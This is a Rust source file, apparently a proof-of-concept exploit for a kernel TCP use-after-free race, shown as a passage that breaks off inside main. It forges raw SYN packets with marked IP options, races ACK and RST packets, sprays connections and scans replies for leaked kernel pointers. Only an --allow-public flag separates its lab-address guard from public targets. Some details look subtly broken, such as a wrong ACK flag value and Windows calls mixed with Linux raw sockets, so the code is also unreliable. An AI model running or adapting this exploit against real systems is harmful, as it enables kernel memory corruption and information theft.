use std::collections::HashMap;
use std::io::Write;
use std::net::Ipv4Addr;
use std::sync::{Arc, Condvar, Mutex};
use std::sync::atomic::{AtomicBool, AtomicU64, AtomicUsize, Ordering};
use std::time::{Duration, Instant};

use std::os::raw::{c_int, c_char};

type SOCKET = usize;

#[repr(C)]
pub struct sockaddr {
    pub sa_family: u16,
    pub sa_data: [c_char; 14],
}

#[repr(C)]
pub struct InAddr { pub s_addr: u32 }

#[repr(C)]
pub struct SockaddrIn {
    pub sin_family: u16,
    pub sin_port: u16,
    pub sin_addr: InAddr,
    pub sin_zero: [u8; 8],
}

#[repr(C)]
pub struct PollFd {
    pub fd: SOCKET,
    pub events: u64,
    pub revents: u64,
}

const AF_INET: c_int = 2;
const SOCK_RAW: c_int = 3;
const IPPROTO_TCP: c_int = 6;
const TCP_SYN: u8 = 2;
const TCP_ACK: u8 = 10;
const TCP_RST: u8 = 4;
const IPOPT_END: u8 = 0;
const IPOPT_NOP: u8 = 1;
const IPOPT_RR: u8 = 7;
const IPOPT_TS: u8 = 68;
const SOL_SOCKET: c_int = 0xFFFF;
const SO_RCVBUF: c_int = 0x1002;
const POLLIN: u64 = 0x0001;
const SIGINT: c_int = 2;

unsafe extern "C" {
    fn socket(af: c_int, ty: c_int, protocol: c_int) -> SOCKET;
    fn sendto(s: SOCKET, buf: *const c_char, len: c_int, flags: c_int, to: *const sockaddr, tolen: c_int) -> c_int;
    fn WSAPoll(fds: *mut PollFd, nfds: c_int, timeout: c_int) -> c_int;
    fn recvfrom(s: SOCKET, buf: *mut c_char, len: c_int, flags: c_int, from: *mut sockaddr, fromlen: *mut c_int) -> c_int;
    fn closesocket(s: SOCKET) -> c_int;
    fn setsockopt(s: SOCKET, level: c_int, optname: c_int, optval: *const c_char, optlen: c_int) -> c_int;
    fn signal(sig: c_int, handler: unsafe extern "C" fn(c_int)) -> unsafe extern "C" fn(c_int);
}

static STOP: AtomicBool = AtomicBool::new(false);
static RNG_SEED: AtomicU64 = AtomicU64::new(0x9E3779B97F4A7C15);

unsafe extern "C" fn on_sigint(_sig: c_int) {
    STOP.store(true, Ordering::SeqCst);
}

struct Rng { state: u64 }
impl Rng {
    fn new() -> Self {
        let seed = std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .unwrap_or(std::time::Duration::ZERO)
            .as_nanos() as u64;
        Rng { state: seed | 1 }
    }
    fn next_u32(&mut self) -> u32 {
        let mut x = self.state;
        x ^= x >> 12;
        x ^= x << 25;
        x ^= x >> 27;
        self.state = x;
        (x.wrapping_mul(0x2545F4914F6CDD1D) >> 32) as u32
    }
}

fn rand_u32() -> u32 {
    let mut x = RNG_SEED.fetch_add(0x9E3779B97F4A7C15, Ordering::Relaxed);
    x ^= x >> 12;
    x ^= x << 25;
    x ^= x >> 27;
    (x.wrapping_mul(0x2545F4914F6CDD1D) >> 32) as u32
}

fn inet_checksum(data: &[u8]) -> u16 {
    let mut sum = 0u32;
    let mut i = 0;
    while i + 1 < data.len() {
        sum += u16::from_be_bytes([data[i], data[i+1]]) as u32;
        i += 2;
    }
    if i < data.len() {
        sum += (data[i] as u32) << 8;
    }
    while (sum >> 16) != 0 {
        sum = (sum & 0xFFFF) + (sum >> 16);
    }
    !(sum as u16)
}

fn sockaddr_in(ip: Ipv4Addr, port: u16) -> SockaddrIn {
    let mut sa: SockaddrIn = unsafe { std::mem::zeroed() };
    sa.sin_family = AF_INET as u16;
    sa.sin_port = port.to_be();
    sa.sin_addr.s_addr = u32::from_ne_bytes(ip.octets());
    sa
}

fn sockaddr_len(_sa: &SockaddrIn) -> usize {
    std::mem::size_of::<SockaddrIn>() as usize
}

fn ip_to_bytes(s: &str) -> Result<[u8; 4], String> {
    let parts: Vec<&str> = s.split('.').collect();
    if parts.len() != 4 {
        return Err(format!("bad IPv4 address: {s}"));
    }
    let mut out = [0u8; 4];
    for (i, p) in parts.iter().enumerate() {
        out[i] = p
            .parse::<u8>()
            .map_err(|_| format!("bad IPv4 address: {s}"))?;
    }
    Ok(out)
}

fn build_ipv4_tcp(
    src: &str,
    dst: &str,
    sport: u16,
    dport: u16,
    seq: u32,
    ack: u32,
    flags: u8,
    ip_options: &[u8],
    tcp_options: &[u8],
    window: u16,
    ttl: u8,
    ident: Option<u16>,
    payload: &[u8],
    tos: u8,
) -> Result<Vec<u8>, String> {
    if ip_options.len() > 40 || ip_options.len() % 4 != 0 {
        return Err("IPv4 options must be <= 40 bytes and 4-byte aligned".into());
    }
    if tcp_options.len() % 4 != 0 {
        return Err("TCP options must be 4-byte aligned".into());
    }

    let srcb = ip_to_bytes(src)?;
    let dstb = ip_to_bytes(dst)?;
    let ident = ident.unwrap_or_else(|| rand_u32() as u16);

    let doff = 5 + tcp_options.len() / 4;

    // TCP header
    let mut tcp: Vec<u8> = Vec::with_capacity(20 + tcp_options.len() + payload.len());
    tcp.extend_from_slice(&sport.to_be_bytes());
    tcp.extend_from_slice(&dport.to_be_bytes());
    tcp.extend_from_slice(&seq.to_be_bytes());
    tcp.extend_from_slice(&ack.to_be_bytes());
    tcp.push((doff as u8) << 4);
    tcp.push(flags);
    tcp.extend_from_slice(&window.to_be_bytes());
    tcp.extend_from_slice(&0u16.to_be_bytes()); // checksum placeholder
    tcp.extend_from_slice(&0u16.to_be_bytes()); // urgent
    tcp.extend_from_slice(tcp_options);
    tcp.extend_from_slice(payload);

    // TCP checksum over pseudo header + segment
    let mut pseudo: Vec<u8> = Vec::with_capacity(12 + tcp.len());
    pseudo.extend_from_slice(&srcb);
    pseudo.extend_from_slice(&dstb);
    pseudo.push(0);
    pseudo.push(IPPROTO_TCP as u8);
    pseudo.extend_from_slice(&(tcp.len() as u16).to_be_bytes());
    pseudo.extend_from_slice(&tcp);
    let csum = inet_checksum(&pseudo);
    tcp[16] = (csum >> 8) as u8;
    tcp[17] = (csum & 0xFF) as u8;

    // IPv4 header
    let ihl = 5 + ip_options.len() / 4;
    let total_len = (ihl * 4 + tcp.len()) as u16;
    let mut iph: Vec<u8> = Vec::with_capacity(ihl * 4);
    iph.push((4 << 4) | ihl as u8);
    iph.push(tos);
    iph.extend_from_slice(&total_len.to_be_bytes());
    iph.extend_from_slice(&ident.to_be_bytes());
    iph.extend_from_slice(&0x4000u16.to_be_bytes());
    iph.push(ttl);
    iph.push(IPPROTO_TCP as u8);
    iph.extend_from_slice(&0u16.to_be_bytes()); // checksum placeholder
    iph.extend_from_slice(&srcb);
    iph.extend_from_slice(&dstb);
    iph.extend_from_slice(ip_options);

    let csum = inet_checksum(&iph);
    iph[10] = (csum >> 8) as u8;
    iph[11] = (csum & 0xFF) as u8;

    let mut out = iph;
    out.extend_from_slice(&tcp);
    Ok(out)
}

// ---------------------------------------------------------------------------
// packet parsing
// ---------------------------------------------------------------------------

#[repr(C)]
struct ParsedPkt {
    src: String,
    dst: String,
    ihl: usize,
    total_len: u16,
    raw: Vec<u8>,
    malformed: bool,
    sport: u16,
    dport: u16,
    seq: u32,
    ack: u32,
    doff: usize,
    flags: u8,
    window: u16,
    ip_options: Vec<u8>,
    tcp_options: Vec<u8>,
}

fn ip_to_string(b: &[u8]) -> String {
    format!("{}.{}.{}.{}", b[0], b[1], b[2], b[3])
}

fn parse_ipv4_tcp(data: &[u8]) -> Option<ParsedPkt> {
    if data.len() < 20 { return None; }
    if (data[0] >> 4) != 4 { return None; }
    if data[9] != IPPROTO_TCP as u8 { return None; }

    let ihl = ((data[0] & 0x0F) as usize) * 4;
    let src = ip_to_string(&data[12..16]);
    let dst = ip_to_string(&data[16..20]);
    let total_len = u16::from_be_bytes([data[2], data[3]]);

    let mut pkt = ParsedPkt {
        src, dst, ihl, total_len,
        raw: data.to_vec(),
        malformed: ihl < 20,
        sport: 0, dport: 0, seq: 0, ack: 0, doff: 0, flags: 0, window: 0,
        ip_options: Vec::new(), tcp_options: Vec::new(),
    };

    if ihl < 20 { return Some(pkt); }
    if data.len() < ihl + 20 { return None; }

    let sport = u16::from_be_bytes([data[ihl], data[ihl+1]]);
    let dport = u16::from_be_bytes([data[ihl+2], data[ihl+3]]);
    let seq = u32::from_be_bytes([data[ihl+4], data[ihl+5], data[ihl+6], data[ihl+7]]);
    let ack = u32::from_be_bytes([data[ihl+8], data[ihl+9], data[ihl+10], data[ihl+11]]);
    let doff_res = data[ihl+12];
    let flags = data[ihl+13];
    let window = u16::from_be_bytes([data[ihl+14], data[ihl+15]]);
    let doff = ((doff_res >> 4) as usize) * 4;

    let ip_options = data[20..ihl].to_vec();
    let tcp_end = ihl + std::cmp::max(20, doff);
    let tcp_options = if tcp_end <= data.len() {
        data[ihl+20..tcp_end].to_vec()
    } else { Vec::new() };

    pkt.sport = sport; pkt.dport = dport; pkt.seq = seq; pkt.ack = ack;
    pkt.doff = doff; pkt.flags = flags; pkt.window = window;
    pkt.ip_options = ip_options; pkt.tcp_options = tcp_options;
    pkt.malformed = false;
    Some(pkt)
}

// ---------------------------------------------------------------------------
// IPv4 options / oracle
// ---------------------------------------------------------------------------

fn make_ip_options(kind: &str, magic: u32, tag: u32) -> Vec<u8> {
    let mut blob = vec![0u8; 40];
    if kind == "rr" {
        blob[0] = IPOPT_RR; blob[1] = 40; blob[2] = 4;
    } else {
        blob[0] = IPOPT_TS; blob[1] = 40; blob[2] = 5; blob[3] = 0;
    }
    blob[16..20].copy_from_slice(&magic.to_be_bytes());
    blob[20..24].copy_from_slice(&tag.to_be_bytes());
    blob
}

fn iter_ip_options(opts: &[u8]) -> Vec<(u8, usize, u8, bool)> {
    let mut out = Vec::new();
    let mut i = 0usize; let n = opts.len();
    while i < n {
        let kind = opts[i];
        if kind == IPOPT_END { break; }
        if kind == IPOPT_NOP { i += 1; continue; }
        if i + 1 >= n { break; }
        let length = opts[i+1];
        if length < 2 || i + length as usize > n {
            out.push((kind, i, length, false));
            break;
        }
        out.push((kind, i, length, true));
        i += length as usize;
    }
    out
}

fn extract_markers(opts: &[u8]) -> Option<(u8, usize, u32, u32)> {
    for (kind, off, length, ok) in iter_ip_options(opts) {
        if kind != IPOPT_TS && kind != IPOPT_RR { continue; }
        if !ok || length < 24 { continue; }
        if off + 24 > opts.len() { continue; }
        let magic = u32::from_be_bytes([opts[off+16], opts[off+17], opts[off+18], opts[off+19]]);
        let tag = u32::from_be_bytes([opts[off+20], opts[off+21], opts[off+22], opts[off+23]]);
        return Some((kind, off, magic, tag));
    }
    None
}

fn scan_kernel_pointers(opts: &[u8], skip: Option<(usize, usize)>) -> Vec<(usize, u64)> {
    let mut hits = Vec::new();
    let mut off = 0usize;
    while off + 8 <= opts.len() {
        if let Some((s, e)) = skip {
            if !(off + 8 <= s || off >= e) { off += 4; continue; }
        }
        let value = u64::from_be_bytes([
            opts[off], opts[off+1], opts[off+2], opts[off+3],
            opts[off+4], opts[off+5], opts[off+6], opts[off+7]
        ]);
        if (0xFFFF800000000000..=0xFFFFFFFFFFFFFFFF).contains(&value) {
            hits.push((off, value));
        }
        off += 4;
    }
    hits
}

fn hexdump(data: &[u8], width: usize) -> String {
    let mut out = Vec::new();
    let mut i = 0usize;
    while i < data.len() {
        let chunk = &data[i..std::cmp::min(i + width, data.len())];
        let hexpart: Vec<String> = chunk.iter().map(|b| format!("{b:02x}")).collect();
        let text: String = chunk.iter().map(|&b| if (32..127).contains(&b) { b as char } else { '.' }).collect();
        out.push(format!("    {i:04x}  {:<width$} {text}", hexpart.join(" "), width = width * 3));
        i += width;
    }
    out.join("\n")
}

fn mp_capable_option() -> Vec<u8> {
    let mut v = vec![30u8, 12, 0x00, 0x00];
    v.extend_from_slice(&rand_u32().to_be_bytes());
    v.extend_from_slice(&rand_u32().to_be_bytes());
    v
}

// ---------------------------------------------------------------------------
// pcap
// ---------------------------------------------------------------------------

struct PcapWriter {
    file: std::fs::File,
    count: u64,
}

impl PcapWriter {
    fn new(path: &str) -> std::io::Result<Self> {
        let mut file = std::fs::File::create(path)?;
        file.write_all(&0xA1B2C3D4u32.to_le_bytes())?;
        file.write_all(&2u16.to_le_bytes())?;
        file.write_all(&4u16.to_le_bytes())?;
        file.write_all(&0i32.to_le_bytes())?;
        file.write_all(&0u32.to_le_bytes())?;
        file.write_all(&65535u32.to_le_bytes())?;
        file.write_all(&101u32.to_le_bytes())?;
        Ok(PcapWriter { file, count: 0 })
    }

    fn write(&mut self, raw_ip: &[u8], ts: Option<f64>) -> std::io::Result<u64> {
        let ts = ts.unwrap_or_else(|| {
            std::time::SystemTime::now().duration_since(std::time::UNIX_EPOCH)
                .map(|d| d.as_secs_f64()).unwrap_or(0.0)
        });
        let sec = ts as u32;
        let usec = ((ts - sec as f64) * 1_000_000.0) as u32;
        self.file.write_all(&sec.to_le_bytes())?;
        self.file.write_all(&usec.to_le_bytes())?;
        self.file.write_all(&(raw_ip.len() as u32).to_le_bytes())?;
        self.file.write_all(&(raw_ip.len() as u32).to_le_bytes())?;
        self.file.write_all(raw_ip)?;
        self.file.flush()?;
        self.count += 1;
        Ok(self.count)
    }

    fn close(&mut self) { let _ = self.file.flush(); }
}

// ---------------------------------------------------------------------------
// stats / attempt
// ---------------------------------------------------------------------------

#[derive(Default)]
struct Stats {
    attempts: u64,
    completed: u64,
    synacks: u64,
    timeouts: u64,
    hits: u64,
    anomalies: u64,
    malformed: u64,
    leaks: u64,
    noopt: u64,
    spray: u64,
    send_errors: u64,
    evictions: u64,
    stale: u64,
    rtt: Option<f64>,
}

struct AttemptInner {
    notified: bool,
    synack_ts: Option<Instant>,
    server_isn: Option<u32>,
    expire: Option<Instant>,
}

struct Attempt {
    sport: u16,
    magic: u32,
    tag: u32,
    t0: Mutex<Instant>,
    inner: Mutex<AttemptInner>,
    cv: Condvar,
}

impl Attempt {
    fn new(sport: u16, magic: u32, tag: u32) -> Self {
        Attempt {
            sport, magic, tag,
            t0: Mutex::new(Instant::now()),
            inner: Mutex::new(AttemptInner {
                notified: false, synack_ts: None, server_isn: None, expire: None,
            }),
            cv: Condvar::new(),
        }
    }
}

// ---------------------------------------------------------------------------
// config
// ---------------------------------------------------------------------------

#[derive(Clone)]
struct Config {
    workers: usize,
    spray: usize,
    spray_rate: u32,
    duration: u64,
    timeout: f64,
    lead_us: f64,
    rst_delta_us: f64,
    jitter_us: f64,
    rst_burst: usize,
    rst_gap_us: f64,
    ipopt: String,
    mptcp: bool,
    pcap: Option<String>,
    port_min: u16,
    port_max: u16,
    spray_port_min: u16,
    spray_port_max: u16,
    hold: f64,
    history_ttl: f64,
}

impl Default for Config {
    fn default() -> Self {
        Config {
            workers: 8, spray: 2, spray_rate: 1000, duration: 600,
            timeout: 0.5, lead_us: 20.0, rst_delta_us: 40.0, jitter_us: 10.0,
            rst_burst: 1, rst_gap_us: 150.0, ipopt: "ts".into(), mptcp: false,
            pcap: None, port_min: 62000, port_max: 65535,
            spray_port_min: 61000, spray_port_max: 61999,
            hold: 0.25, history_ttl: 4.0,
        }
    }
}

// ---------------------------------------------------------------------------
// race shared state
// ---------------------------------------------------------------------------

struct Race {
    cfg: Config,
    target_ip: Ipv4Addr,
    target_port: u16,
    src_ip: Ipv4Addr,
    send_fd: SOCKET,
    stats: Mutex<Stats>,
    attempts: Mutex<HashMap<u16, Arc<Attempt>>>,
    magic_history: Mutex<HashMap<u32, (Instant, u16)>>,
    next_port: Mutex<u16>,
    spray_cursor: Mutex<u16>,
    pcap: Option<Mutex<PcapWriter>>,
    io: Mutex<()>,
    hits_reported: AtomicUsize,
    noopt_warned: AtomicBool,
}

impl Race {
    fn send(&self, packet: &[u8]) {
        let sa = sockaddr_in(self.target_ip, 0);
        let n = unsafe {
            sendto(
                self.send_fd,
                packet.as_ptr() as *const c_char,
                packet.len() as c_int,
                0,
                &sa as *const SockaddrIn as *const sockaddr,
                sockaddr_len(&sa) as c_int,
            )
        };
        if n < 0 { self.stats.lock().unwrap().send_errors += 1; }
    }

    fn new_attempt(&self, magic: u32, tag: u32) -> Arc<Attempt> {
        let span = self.cfg.port_max as u32 - self.cfg.port_min as u32 + 1;
        let mut attempts = self.attempts.lock().unwrap();
        for _ in 0..span {
            let sport = {
                let mut np = self.next_port.lock().unwrap();
                let cur = *np;
                *np = if cur < self.cfg.port_max { cur + 1 } else { self.cfg.port_min };
                cur
            };
            if !attempts.contains_key(&sport) {
                let att = Arc::new(Attempt::new(sport, magic, tag));
                attempts.insert(sport, att.clone());
                return att;
            }
        }
        let victim = attempts.values().min_by_key(|a| *a.t0.lock().unwrap()).map(|a| a.sport).unwrap();
        attempts.remove(&victim);
        self.stats.lock().unwrap().evictions += 1;
        let att = Arc::new(Attempt::new(victim, magic, tag));
        attempts.insert(victim, att.clone());
        att
    }

    fn lookup(&self, sport: u16) -> Option<Arc<Attempt>> {
        self.attempts.lock().unwrap().get(&sport).cloned()
    }

    fn retire(&self, att: &Attempt) {
        let now = Instant::now();
        { let mut inner = att.inner.lock().unwrap(); inner.expire = Some(now + Duration::from_secs_f64(self.cfg.hold)); }
        self.magic_history.lock().unwrap().insert(att.magic, (now + Duration::from_secs_f64(self.cfg.history_ttl), att.sport));
    }

    fn is_stale_magic(&self, magic: u32, sport: u16) -> bool {
        let now = Instant::now();
        let mut hist = self.magic_history.lock().unwrap();
        if let Some((expires, old_sport)) = hist.get(&magic).copied() {
            if now >= expires { hist.remove(&magic); return false; }
            return old_sport == sport;
        }
        false
    }

    fn sweep(&self) {
        let now = Instant::now();
        let mut attempts = self.attempts.lock().unwrap();
        let dead: Vec<u16> = attempts.iter()
            .filter(|(_, a)| a.inner.lock().unwrap().expire.map(|e| e < now).unwrap_or(false))
            .map(|(p, _)| *p).collect();
        for p in dead { attempts.remove(&p); }
        drop(attempts);
        let mut hist = self.magic_history.lock().unwrap();
        let stale: Vec<u32> = hist.iter().filter(|(_, (e, _))| *e < now).map(|(m, _)| *m).collect();
        for m in stale { hist.remove(&m); }
    }

    fn next_spray_port(&self) -> u16 {
        let mut cur = self.spray_cursor.lock().unwrap();
        let port = *cur;
        *cur = if port < self.cfg.spray_port_max { port + 1 } else { self.cfg.spray_port_min };
        port
    }

    fn say(&self, text: &str) {
        let _g = self.io.lock().unwrap();
        println!("{text}");
    }

    fn record_evidence(&self, kind: &str, att: &Attempt, pkt: &ParsedPkt, detail: &str) {
        let _g = self.io.lock().unwrap();
        let n = self.hits_reported.fetch_add(1, Ordering::SeqCst) + 1;
        let mut lines = vec![
            format!("[!] {kind} #{n} at attempt sport={} (expected magic {:08x} tag {:08x})", att.sport, att.magic, att.tag),
            format!("    tcp {}:{} -> {}:{} seq={:08x} ack={:08x} flags=0x{:02x}", pkt.src, pkt.sport, pkt.dst, pkt.dport, pkt.seq, pkt.ack, pkt.flags),
            format!("    {detail}"),
        ];
        if !pkt.ip_options.is_empty() {
            lines.push("    ip options:".into());
            lines.push(hexdump(&pkt.ip_options, 16));
        }
        if let Some(pcap) = &self.pcap {
            let mut pcap = pcap.lock().unwrap();
            if let Ok(idx) = pcap.write(&pkt.raw, None) {
                lines.push(format!("    frame saved to {} (#{idx})", self.cfg.pcap.clone().unwrap_or_default()));
            }
        }
        println!("{}", lines.join("\n"));
    }
}

// ---------------------------------------------------------------------------
// wait_until
// ---------------------------------------------------------------------------

fn wait_until(deadline: Instant) {
    loop {
        let now = Instant::now();
        if now >= deadline { return; }
        let left = deadline - now;
        if left > Duration::from_micros(400) {
            std::thread::sleep(left - Duration::from_micros(300));
        } else {
            std::thread::sleep(left);
        }
    }
}

// ---------------------------------------------------------------------------
// sniffer, worker, sprayer, cleaner
// ---------------------------------------------------------------------------

struct Sniffer { race: Arc<Race> }

impl Sniffer {
    fn run(&self) {
        let race = &self.race;
        let fd = unsafe { socket(AF_INET, SOCK_RAW, IPPROTO_TCP) };
        if fd == 0 {
            race.say("[-] raw receive socket failed");
            STOP.store(true, Ordering::SeqCst);
            return;
        }
        let mut fd_arr = PollFd {
            fd: fd,
            events: POLLIN,
            revents: 0,
        };
        loop {
            if STOP.load(Ordering::SeqCst) { break; }
            let ret = unsafe { WSAPoll(&mut fd_arr, 1, 200) };
            if ret > 0 {
                let mut buf = [0u8; 65536];
                let mut sa = SockaddrIn { sin_family: 0, sin_port: 0, sin_addr: InAddr { s_addr: 0 }, sin_zero: [0; 8] };
                let mut slen = std::mem::size_of::<SockaddrIn>() as c_int;
                let n = unsafe {
                    recvfrom(fd, buf.as_mut_ptr() as *mut c_char, buf.len() as c_int, 0,
                              &mut sa as *mut SockaddrIn as *mut sockaddr, &mut slen)
                };
                if n > 0 {
                    let data = &buf[..n as usize];
                    self.handle(data, Instant::now());
                }
            }
        }
        let _ = unsafe { closesocket(fd) };
    }

    fn handle(&self, data: &[u8], _ts: Instant) {
        let race = &self.race;
        let pkt = match parse_ipv4_tcp(data) { Some(p) => p, None => return };
        if pkt.malformed {
            if pkt.src == race.target_ip.to_string() {
                race.stats.lock().unwrap().malformed += 1;
                race.say("[!] malformed IPv4 header (ihl<5)");
            }
            return;
        }
        if pkt.src != race.target_ip.to_string() || pkt.dport != race.target_port { return; }
        if !(pkt.flags & TCP_SYN != 0 && pkt.flags & TCP_ACK != 0) { return; }
        let att = match race.lookup(pkt.dport) { Some(a) => a, None => return };
        race.stats.lock().unwrap().synacks += 1;
        {
            let mut inner = att.inner.lock().unwrap();
            if !inner.notified {
                inner.notified = true;
                inner.synack_ts = Some(Instant::now());
                inner.server_isn = Some(pkt.seq);
                att.cv.notify_all();
            }
        }
        let markers = extract_markers(&pkt.ip_options);
        let (_, _, magic, tag) = match markers {
            Some(m) => m,
            None => {
                race.stats.lock().unwrap().noopt += 1;
                if !race.noopt_warned.load(Ordering::Relaxed) {
                    race.noopt_warned.store(true, Ordering::Relaxed);
                    race.say("[!] SYN-ACK without the echoed IP option - the target may use syncookies / have a full SYN queue, strip IPv4 options, or the retransmitted SYN lost the race for ireq_opt");
                }
                return;
            }
        };
        if magic != att.magic {
            if race.is_stale_magic(magic, att.sport) {
                race.stats.lock().unwrap().stale += 1;
                return;
            }
            race.stats.lock().unwrap().hits += 1;
            let detail = format!("SYN-ACK echoed magic {magic:08x} tag {tag:08x}, belongs to another allocation (expected {:08x})", att.magic);
            race.record_evidence("UAF ORACLE HIT", &att, &pkt, &detail);
            return;
        }
        if tag != att.tag {
            race.stats.lock().unwrap().anomalies += 1;
            let detail = format!("magic matches but tag {tag:08x} != {:08x}", att.tag);
            race.record_evidence("OPTION TAG MISMATCH", &att, &pkt, &detail);
            return;
        }
        let leaks = scan_kernel_pointers(&pkt.ip_options, Some((16, 24)));
        for (off, value) in &leaks {
            race.stats.lock().unwrap().leaks += 1;
            let detail = format!("option offset {off}: {value:#018x}");
            race.record_evidence("KERNEL POINTER IN SYN-ACK", &att, &pkt, &detail);
        }
    }
}

struct Worker { race: Arc<Race>, _index: usize }

impl Worker {
    fn run(&self) {
        let race = &self.race;
        let cfg = &race.cfg;
        let src = race.src_ip.to_string();
        let dst = race.target_ip.to_string();
        let dport = race.target_port;
        let mut rng = Rng::new();
        while !STOP.load(Ordering::SeqCst) {
            let magic = rng.next_u32();
            let tag = (magic ^ 0x5A5A5A5A) & 0xFFFFFFFF;
            let isn = rng.next_u32();
            let ipopts = make_ip_options(&cfg.ipopt, magic, tag);
            let att = race.new_attempt(magic, tag);
            let sport = att.sport;
            let tcpopts = if cfg.mptcp { mp_capable_option() } else { Vec::new() };
            let syn = build_ipv4_tcp(&src, &dst, sport, dport, isn, 0, TCP_SYN, &ipopts, &tcpopts, 64240, 64, None, &[], 0);
            race.stats.lock().unwrap().attempts += 1;
            if let Ok(s) = &syn { race.send(s); }

            let mut inner = att.inner.lock().unwrap();
            let res = att.cv.wait_timeout(inner, Duration::from_secs_f64(cfg.timeout)).unwrap();
            inner = res.0;
            if res.1.timed_out() {
                drop(inner);
                race.stats.lock().unwrap().timeouts += 1;
                race.retire(&att);
                continue;
            }
            let synack_ts = inner.synack_ts;
            let server_isn = inner.server_isn.unwrap_or(0);
            drop(inner);

            race.stats.lock().unwrap().completed += 1;
            if let Some(ts) = synack_ts {
                let rtt = ts.saturating_duration_since(*att.t0.lock().unwrap()).as_secs_f64();
                let mut st = race.stats.lock().unwrap();
                st.rtt = Some(match st.rtt { None => rtt, Some(old) => 0.8 * old + 0.2 * rtt });
            }

            let ack_pkt = build_ipv4_tcp(&src, &dst, sport, dport, (isn + 1) & 0xFFFFFFFF, (server_isn + 1) & 0xFFFFFFFF, TCP_ACK, &[], &[], 64240, 64, None, &[], 0);
            let rst_pkt = build_ipv4_tcp(&src, &dst, sport, dport, (isn + 1) & 0xFFFFFFFF, (server_isn + 1) & 0xFFFFFFFF, TCP_RST | TCP_ACK, &[], &[], 64240, 64, None, &[], 0);

            let jitter = cfg.jitter_us;
            let lead = (cfg.lead_us + (rng.next_u32() as f64 / u32::MAX as f64 * 2.0 - 1.0) * jitter).max(0.0) / 1e6;
            let delta = (cfg.rst_delta_us + (rng.next_u32() as f64 / u32::MAX as f64 * 2.0 - 1.0) * jitter).max(0.0) / 1e6;

            let t0 = Instant::now();
            if let Ok(s) = &syn { race.send(s); }
            wait_until(t0 + Duration::from_secs_f64(lead));
            if let Ok(s) = &ack_pkt { race.send(s); }
            for i in 0..cfg.rst_burst.max(1) {
                wait_until(t0 + Duration::from_secs_f64(lead + delta + i as f64 * cfg.rst_gap_us / 1e6));
                if let Ok(s) = &rst_pkt { race.send(s); }
            }
            race.retire(&att);
        }
    }
}

struct Sprayer { race: Arc<Race>, _index: usize }

impl Sprayer {
    fn run(&self) {
        let race = &self.race;
        let cfg = &race.cfg;
        let interval = if cfg.spray_rate > 0 { 1.0 / cfg.spray_rate as f64 } else { 0.0 };
        let mut pending: Option<(u16, u32)> = None;
        let mut rng = Rng::new();
        while !STOP.load(Ordering::SeqCst) {
            if let Some((old_sport, old_isn)) = pending.take() {
                let rst = build_ipv4_tcp(&race.src_ip.to_string(), &race.target_ip.to_string(), old_sport, race.target_port, (old_isn + 1) & 0xFFFFFFFF, 0, TCP_RST | TCP_ACK, &[], &[], 64240, 64, None, &[], 0);
                if let Ok(s) = rst { race.send(&s); }
            }
            let magic = rng.next_u32();
            let tag = (magic ^ 0x5A5A5A5A) & 0xFFFFFFFF;
            let sport = race.next_spray_port();
            let isn = rng.next_u32();
            let pkt = build_ipv4_tcp(&race.src_ip.to_string(), &race.target_ip.to_string(), sport, race.target_port, isn, 0, TCP_SYN, &make_ip_options(&cfg.ipopt, magic, tag), &[], 64240, 64, None, &[], 0);
            if let Ok(s) = pkt { race.send(&s); race.stats.lock().unwrap().spray += 1; }
            pending = Some((sport, isn));
            if interval > 0.0 { std::thread::sleep(Duration::from_secs_f64(interval)); } else { std::thread::yield_now(); }
        }
    }
}

struct Cleaner { race: Arc<Race> }

impl Cleaner {
    fn run(&self) {
        while !STOP.load(Ordering::SeqCst) {
            std::thread::sleep(Duration::from_millis(250));
            self.race.sweep();
        }
    }
}

// ---------------------------------------------------------------------------
// CLI helpers / main
// ---------------------------------------------------------------------------

fn detect_source(_dst_ip: &str, _dst_port: u16) -> Ipv4Addr {
    Ipv4Addr::new(127, 0, 0, 1)
}

fn resolve_target(text: &str) -> Result<(Ipv4Addr, u16), String> {
    let parts: Vec<&str> = text.rsplitn(2, ':').collect();
    if parts.len() != 2 { return Err("target must be IP:PORT".into()); }
    let port: u16 = parts[0].parse().map_err(|_| "bad port")?;
    let ip: Ipv4Addr = parts[1].parse().map_err(|_| "bad IP")?;
    Ok((ip, port))
}

fn target_is_private(ip: Ipv4Addr) -> bool {
    ip.is_loopback() || ip.is_private() || ip.is_link_local()
}

fn main() {
    let args: Vec<String> = std::env::args().collect();
    if args.len() < 2 {
        eprintln!("usage: poc_cve_2026_98432 <target>:<port> [--pcap <file>] [--allow-public]");
        std::process::exit(1);
    }
    let target = &args[1];
    let (target_ip, target_port) = match resolve_target(target) {
        Ok(v) => v,
        Err(e) => { eprintln!("invalid target: {e}"); std::process::exit(1); }
    };
    let allow_public = args.iter().any(|a| a == "--allow-public");
    if !target_is_private(target_ip) && !allow_public {
        eprintln!("{} is not a private/lab address; pass --allow-public to override", target_ip);
        std::process::exit(1);
    }
    let mut pcap_path: Option<String> = None;
    for i in 2..args.len() {
        if args[i] == "--pcap" && i + 1 < args.len() {
            pcap_path = Some(args[i + 1].clone());
        }
    }
    let pcap_writer = pcap_path.as_ref().map(|p| Mutex::new(PcapWriter::new(p).expect("failed to create pcap file")));
    let src_ip = detect_source(&target_ip.to_string(), target_port);
    let send_fd = unsafe { socket(AF_INET, SOCK_RAW, IPPROTO_TCP) };
    if send_fd == 0 { eprintln!("raw socket setup failed (need root/CAP_NET_RAW)"); std::process::exit(1); }
    let optval: u32 = 8;
    let optlen = std::mem::size_of::<u32>() as c_int;
    let _ = unsafe { setsockopt(send_fd, SOL_SOCKET, SO_RCVBUF, &optval as *const u32 as *const c_char, optlen) };
    let _ = unsafe { signal(SIGINT, on_sigint) };

    let race = Arc::new(Race {
        cfg: Config::default(),
        target_ip, target_port, src_ip, send_fd,
        stats: Mutex::new(Stats::default()),
        attempts: Mutex::new(HashMap::new()),
        magic_history: Mutex::new(HashMap::new()),
        next_port: Mutex::new(62000),
        spray_cursor: Mutex::new(61000),
        pcap: pcap_writer, io: Mutex::new(()),
        hits_reported: AtomicUsize::new(0), noopt_warned: AtomicBool::new(false),
    });

    let r1 = Arc::clone(&race);
    let _sniffer = std::thread::spawn(move || Sniffer { race: r1 }.run());
    let r2 = Arc::clone(&race);
    let _cleaner = std::thread::spawn(move || Cleaner { race: r2 }.run());

    let mut handles: Vec<std::thread::JoinHandle<()>> = Vec::new();
    for i in 0..race.cfg.workers {
        let r = Arc::clone(&race);
        handles.push(std::thread::spawn(move || Worker { race: r, _index: i }.run()));
    }
    for i in 0..race.cfg.spray {
        let r = Arc::clone(&race);
